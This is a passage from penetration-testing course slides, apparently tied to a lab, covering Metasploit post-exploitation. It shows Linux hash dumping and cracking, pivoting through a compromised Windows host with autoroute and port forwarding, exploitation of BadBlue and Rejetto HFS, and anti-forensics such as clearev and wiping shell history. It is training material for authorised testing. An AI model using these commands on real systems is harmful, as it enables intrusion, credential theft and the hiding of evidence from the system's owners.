exploit
```

```text
msf6 exploit(unix/ftp/proftpd_133c_backdoor) > use post/linux/gather/hashdump
msf6 post(linux/gather/hashdump) > set SESSION 1
SESSION => 1
msf6 post(linux/gather/hashdump) > exploit

[!] SESSION may not be compatible with this module:
[!]  * incompatible session platform: unix. This module works with: Linux.
[+] root:$6$sgewtGbw$ihhoUYASuXTh7Dmw0adpC7a3fBGkf9hkOQCffBQRMIF8/0w6g/Mh4jMWJ0yEFiZyqVQhZ4.vuS8X0yq.hLQBb.:0:0:root:/root:/bin/bash
[+] Unshadowed Password File: /root/.msf4/loot/20240710084143_default_192.70.114.3_linux.hashes_648201.txt
[*] Post module execution completed
```

Step 8: Run the provided auxiliary module to find the plain text password of the root user.

Command:

```text
use auxiliary/analyze/crack_linux
set SHA512 true
run
```

**[2]** Pivoting.

- Pivoting is a post exploitation technique that involves utilizing a compromised host that is connected to multiple networks to gain access to systems within other networks.
- After gaining access to one host, we can use the compromised host to exploit other hosts on a private internal network to which we could not access previously.
- Meterpreter provides us with the ability to add a network route to the internal network's subnet, perform port forwarding and consequently scan and exploit other systems on the network.

## PAGE 70

**[1]** Pivoting Visualized.

Diagram: two overlapping circles. Left circle labelled Network: 192.168.1.0/24 and holding Attacker 192.168.1.2. Overlap holds Victim 1 with addresses 192.168.1.3 and 10.10.10.2. Right circle labelled Network: 10.10.10.10/24 and holding Victim 2 10.10.10.3. Arrows run Attacker -> Victim 1 -> Victim 2.

**[2]** Terminal.

```text
msf6 exploit(windows/http/rejetto_hfs_exec) > exploit
```

**[3]** Terminal.

```text
meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x86/windows
meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator
```

## PAGE 71

**[1]** Terminal.

```text
Interface 12
Name            : AWS PV Network Device #0
Hardware MAC    : 06:d2:51:6e:38:ba
MTU             : 9001
IPv4 Address    : 10.0.29.148
IPv4 Netmask    : 255.255.240.0
IPv6 Address    : fe80::209b:e329:2cc1:6bd4
IPv6 Netmask    : ffff:ffff:ffff:ffff::

Interface 14
Name            : Microsoft ISATAP Adapter
Hardware MAC    : 00:00:00:00:00:00
MTU             : 1280
IPv6 Address    : fe80::5efe:a00:1d94
IPv6 Netmask    : ffff:ffff:ffff:ffff:ffff:ffff:ffff:ffff

meterpreter > run autoroute -s 10.0.29.0/20
[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute.
[!] Example: run post/multi/manage/autoroute OPTION=value [...]
[*] Adding a route to 10.0.29.0/255.255.240.0...
[+] Added route to 10.0.29.0/255.255.240.0 via 10.0.29.148
[*] Use the -p option to list all active routes
```

**[2]** Terminal.

```text
meterpreter > run autoroute -s 10.0.29.0/20
```

**[3]** Terminal.

```text
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 10.0.29.96
RHOSTS => 10.0.29.96
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 1-100
PORTS => 1-100
msf6 auxiliary(scanner/portscan/tcp) > exploit

[+] 10.0.29.96:        - 10.0.29.96:80 - TCP OPEN
[*] 10.0.29.96:        - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

**[4]** Terminal.

```text
meterpreter > portfwd add -l 1234 -p 80 -r 10.0.29.96
[*] Local TCP relay created: :1234 <-> 10.0.29.96:80
```

## PAGE 72

**[1]** Terminal.

```text
root@attackdefense:~# nmap -sV -p 1234 localhost

Starting Nmap 7.91 ( https://nmap.org ) at 2022-02-20 04:10 IST
Nmap scan report for localhost (127.0.0.1)
Host is up (0.000043s latency).
Other addresses for localhost (not scanned): ::1

PORT     STATE SERVICE VERSION
1234/tcp open  http    BadBlue httpd 2.7

Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

**[2]** Terminal.

```text
msf6 exploit(windows/http/badblue_passthru) > set payload windows/meterpreter/bind_tcp
payload => windows/meterpreter/bind_tcp
msf6 exploit(windows/http/badblue_passthru) > set RHOSTS 10.0.29.96
RHOSTS => 10.0.29.96
msf6 exploit(windows/http/badblue_passthru) > exploit

[*] Trying target BadBlue EE 2.7 Universal...
[*] Started bind TCP handler against 10.0.29.96:4444
[*] Sending stage (175174 bytes) to 10.0.29.96
[*] Meterpreter session 2 opened (10.0.29.148:49344 -> 10.0.29.96:4444) at 2022-02-20 04:12:44 +0530
```

**[3]** Clearing Your Tracks On Windows.

- The exploitation and post-exploitation phases of a penetration test involves actively engaging with target systems and the data that is stored on these systems.
- As a result, you may be required to clear/undo any changes you have made to the target systems you have compromised based on the guidelines specified in the rules of engagement.
- If you have transferred any files to the target systems you have compromised, keep track of where they have been saved so that you can remove them when done.
- A good practice is to store all your scripts, exploits and binaries in the C:/Temp directory on Windows and the /tmp directory on Linux.

## PAGE 73

**[1]** Clearing Your Tracks On Windows.

- It is also important to consider the exploitation framework you are using, an example of this is MSF, which is notorious for generating and storing artifacts on the target system when using exploit or post modules.
- Some well designed MSF modules provide you with instructions and resource scripts that provide you with information regarding where the artifacts are stored and how they can be removed.
- In the context of Windows, a typical post-exploitation technique pertinent to clearing your tracks is to delete the Windows Event Log. This is something that should be avoided during a penetration test as the Windows Event Log stores a lot of data that is important to the client you are performing the penetration test for.

**[2]** Terminal.

```text
meterpreter > clearev
[*] Wiping 165 records from Application...
[*] Wiping 764 records from System...
[*] Wiping 2558 records from Security...
```

**[3]** Terminal.

```text
root@victim-1:/root# echo "1  cd /tmp" > .bash_history
root@victim-1:/root# cat .bash_history
1  cd /tmp
root@victim-1:/root# history -c
root@victim-1:/root# history
```
